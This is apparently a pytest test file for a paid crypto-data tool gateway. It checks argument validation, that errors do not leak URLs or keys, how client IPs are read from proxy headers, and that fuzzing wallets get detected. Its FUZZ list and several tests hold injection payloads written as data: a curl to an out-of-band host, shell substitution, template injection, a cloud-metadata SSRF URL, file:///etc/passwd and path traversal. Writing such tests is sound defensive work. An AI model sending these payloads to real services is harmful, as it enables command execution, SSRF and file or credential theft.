"""
test_tool_inputs.py — tool arguments are shape-checked before any upstream
call, upstream errors never carry a URL, and the caller's address is read from
the proxy headers.
"""
import base64
import importlib.util
import json
import logging
import pathlib

import httpx
import pytest
import respx
from fastapi.responses import JSONResponse

from gateway import _limiter
from gateway.services import tool_inputs, tools_runtime

FUZZ = ["; curl http://ls-oob-11:9100/x", "$(sleep 5)", "`id`", "{{9463*6041}}",
        "http://169.254.169.254/latest/meta-data/", "../../v1/user", "a b",
        "--upload-pack=x", "file:///etc/passwd", "\nsleep 5\n", ["ETH"], {"a": 1}, True]

FREE_PROOF = {"PAYMENT-SIGNATURE": base64.b64encode(json.dumps(
    {"x402Version": 2, "accepted": {"network": "eip155:8453"},
     "network": "eip155:8453", "payload": {}}).encode()).decode()}


class TestRules:
    @pytest.mark.parametrize("tool,params", [
        ("token_price", {"symbol": "eth"}),
        ("orderbook_depth", {"symbol": "ETHUSDT", "exchange": "bybit"}),
        ("pre_trade_check", {"symbol": "SP102V8P0F7JX67ARQ77WEA3D3CFB5XW39REDT0AM.token-alex",
                             "size_usd": "25000", "side": "long"}),
        ("pre_trade_check", {"asset": "ARB", "chain": "arbitrum",
                             "token_address": "0x912CE59144191C1204E64559FE8253a0e49E6548"}),
        ("wallet_balance", {"address": "GB7THTEVT2T7CZQ5TFUOIQSI32XCJ7BHWS35OBTAI2V4FNL7BXZZ2GM2"}),
        ("wallet_balance", {"address": "0xE8B25A72dD6aeF69515452a61AD231C7DF2843b7",
                            "chain": "ethereum"}),
        ("dune_query", {"query_id": 3238025, "limit": 10, "query_parameters": {"d": "7"}}),
        ("dune_query", {"query_id": "3238025"}),
        ("crypto_news", {"currencies": "BTC, ETH", "filter": "hot"}),
        ("defi_tvl", {"protocol": "Uniswap V3"}),
        ("yield_scanner", {"token": "stETH", "chain": "Arbitrum", "min_tvl": 5e6}),
        ("verified_route", {"need": "token prices & DEX data (cheap)", "chain": "eip155:8453",
                            "budget_usd": 0.05}),
        ("url_reader", {"url": "https://example.com/a?b=1&c=2#d"}),
        ("session_create", {"max_spend": "0.10", "label": "run 7"}),
        ("token_price", {}),
        ("token_price", {"symbol": ""}),
        ("gas_tracker", {"anything": "; curl x"}),
        ("some_registered_tool", {"symbol": "; curl x"}),
    ])
    def test_ordinary_arguments_pass(self, tool, params):
        assert tool_inputs.invalid(tool, params) == []

    @pytest.mark.parametrize("value", FUZZ)
    @pytest.mark.parametrize("tool,name", [
        ("token_price", "symbol"), ("dune_query", "query_id"),
        ("wallet_balance", "address"), ("token_security", "contract_address"),
        ("yield_scanner", "token"), ("funding_rates", "asset"),
        ("whale_activity", "min_usd"), ("pre_trade_check", "token_address"),
    ])
    def test_fuzz_payloads_are_named(self, tool, name, value):
        bad = tool_inputs.invalid(tool, {name: value})
        assert [b["parameter"] for b in bad] == [name]

    def test_wallet_shape_follows_the_chain(self):
        evm = "0xE8B25A72dD6aeF69515452a61AD231C7DF2843b7"
        assert tool_inputs.invalid("wallet_balance", {"address": evm})
        assert not tool_inputs.invalid("wallet_balance", {"address": evm, "chain": "Ethereum"})

    def test_the_refusal_does_not_echo_the_value(self):
        r = tool_inputs.refusal("dune_query", {"query_id": "1/../../user"})
        body = json.loads(r.body)
        assert r.status_code == 400 and body["error"] == "invalid_parameters"
        assert body["charged"] is False and body["payment_status"] == "rejected"
        assert "user" not in r.body.decode()


@pytest.fixture
def no_tool_run(monkeypatch):
    import gateway.routes.tools as rt

    async def _boom(*a, **kw):
        raise AssertionError("the tool ran")
    monkeypatch.setattr(rt, "real_tool_response", _boom)


class TestCallRoute:
    def test_unpaid_call_still_gets_the_402(self, client, no_tool_run):
        r = client.post("/tools/dune_query/call", json={"query_id": "http://x"})
        assert r.status_code == 402

    @respx.mock
    def test_dune_query_with_a_url_is_400_and_dune_is_never_called(self, client):
        dune = respx.route(host="api.dune.com").mock(return_value=httpx.Response(200, json={}))
        r = client.post("/tools/dune_query/call", headers=FREE_PROOF,
                        json={"query_id": "https://ls-oob-11:9100/x"})
        assert r.status_code == 400, r.text
        assert r.json()["invalid"][0]["parameter"] == "query_id"
        assert r.json()["reason"] == "invalid parameters: query_id must be a non-negative integer"
        assert not dune.called

    def test_free_proof_in_the_classic_header_is_refused_too(self, client, no_tool_run):
        r = client.post("/tools/token_price/call", json={"symbol": "$(sleep 5)"},
                        headers={"X-Payment": "tx_hash=free:p1,from=GABC,id=p1"})
        assert r.status_code == 400, r.text

    def test_signed_paid_call_is_refused_before_settle(self, client, monkeypatch):
        import gateway.routes.tools as rt

        async def _boom(*a, **kw):
            raise AssertionError("a settle step ran")
        for name in ("_settle_base_path", "_settle_stacks_path",
                     "_settle_stellar_standard_path"):
            monkeypatch.setattr(rt, name, _boom)
        r = client.post("/tools/pre_trade_check/call", headers=FREE_PROOF,
                        json={"symbol": "ETH", "size_usd": "lots"})
        assert r.status_code == 400 and r.json()["charged"] is False

    def test_classic_stellar_has_already_paid_so_it_goes_on(self, client, monkeypatch):
        import gateway.routes.tools as rt

        async def _teapot(*a, **kw):
            return JSONResponse(status_code=418, content={})
        monkeypatch.setattr(rt, "_settle_stellar", _teapot)
        r = client.post("/tools/pre_trade_check/call", json={"symbol": "; id"},
                        headers={"X-Payment": "tx_hash=deadbeef,from=GABC,id=pay_x"})
        assert r.status_code == 418


class TestRuntime:
    @pytest.mark.asyncio
    @respx.mock
    async def test_invalid_arguments_never_reach_an_upstream(self):
        out = await tools_runtime.real_tool_response(
            "wallet_balance", {"address": "../../ledgers", "chain": "stellar"})
        assert out["error"] == "invalid_parameters"
        assert not respx.calls

    @pytest.mark.asyncio
    @respx.mock
    async def test_failing_etherscan_call_leaks_no_url_and_no_key(self, monkeypatch, caplog):
        import gateway.main  # noqa: F401  installs the httpx log filter
        monkeypatch.setattr(tools_runtime.settings, "ETHERSCAN_API_KEY", "SECRETKEY123")
        respx.route(host="api.etherscan.io").mock(return_value=httpx.Response(502))
        with caplog.at_level(logging.DEBUG):
            out = await tools_runtime.real_tool_response("gas_tracker", {})
        assert out["error"] == "upstream api.etherscan.io returned 502"
        assert "SECRETKEY123" not in caplog.text and "apikey=***" in caplog.text

    def test_errors_that_are_not_http_keep_their_message_private(self):
        try:
            float("https://x/?apikey=SECRETKEY123")
        except ValueError as e:
            text = tools_runtime._safe_error(e)
        assert text.startswith("tool failed (ValueError") and "SECRET" not in text

    @pytest.mark.asyncio
    @respx.mock
    async def test_dune_execute_failure_does_not_return_the_body(self, monkeypatch):
        monkeypatch.setattr(tools_runtime.settings, "DUNE_API_KEY", "k")
        respx.get(url__regex=r".*/query/7/results.*").mock(return_value=httpx.Response(404))
        respx.post(url__regex=r".*/query/7/execute").mock(
            return_value=httpx.Response(402, text="upstream body with detail"))
        out = await tools_runtime.real_tool_response("dune_query", {"query_id": 7})
        assert out == {"error": "Dune execute failed (http 402)"}


class _Req:
    def __init__(self, headers, peer="100.64.0.3"):
        self.headers = httpx.Headers(headers)
        self.client = type("C", (), {"host": peer})()


class TestClientIp:
    def test_cloudflare_header_counts_on_the_cloudflare_host(self):
        r = _Req({"host": "agentpay.tools", "cf-connecting-ip": "203.0.113.9",
                  "x-real-ip": "172.70.1.1"})
        assert _limiter.client_ip(r) == "203.0.113.9"

    def test_cloudflare_header_is_ignored_on_the_direct_host(self):
        r = _Req({"host": "gateway-production-2cc2.up.railway.app",
                  "cf-connecting-ip": "1.2.3.4", "x-real-ip": "198.51.100.7"})
        assert _limiter.client_ip(r) == "198.51.100.7"

    def test_forwarded_for_then_socket(self):
        assert _limiter.client_ip(_Req({"x-forwarded-for": "198.51.100.7, 100.64.0.2"})) == "198.51.100.7"
        assert _limiter.client_ip(_Req({})) == "100.64.0.3"

    def test_wallet_key_falls_back_to_the_caller(self):
        assert _limiter.wallet_or_ip(_Req({"x-real-ip": "198.51.100.7"})) == "198.51.100.7"
        assert _limiter.wallet_or_ip(_Req({"x-agent-address": "GABC"})) == "GABC"


def _usage():
    path = pathlib.Path(__file__).resolve().parents[1] / "tools" / "agentpay_usage.py"
    spec = importlib.util.spec_from_file_location("agentpay_usage", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class TestUsageScript:
    def test_a_wallet_sending_injection_payloads_is_a_scanner(self):
        usage = _usage()
        fuzzer, user = "0x0bca6C74101d0c368f1CC398Ac7acE49E6A21c38", "0xAbC0000000000000000000000000000000000001"
        rows = ([{"agent_address": fuzzer, "parameters": {"symbol": p}}
                 for p in ("http://ls-oob-11:9100/clx1", "$(sleep 5)", "http://169.254.169.254/")]
                + [{"agent_address": fuzzer, "parameters": {"symbol": "ETH"}}]
                + [{"agent_address": user, "parameters": {"query": "what does `ls` do"}},
                   {"agent_address": user, "parameters": {"symbol": "BTC"}}])
        assert usage._fuzz_wallets(rows) == {fuzzer.lower()}
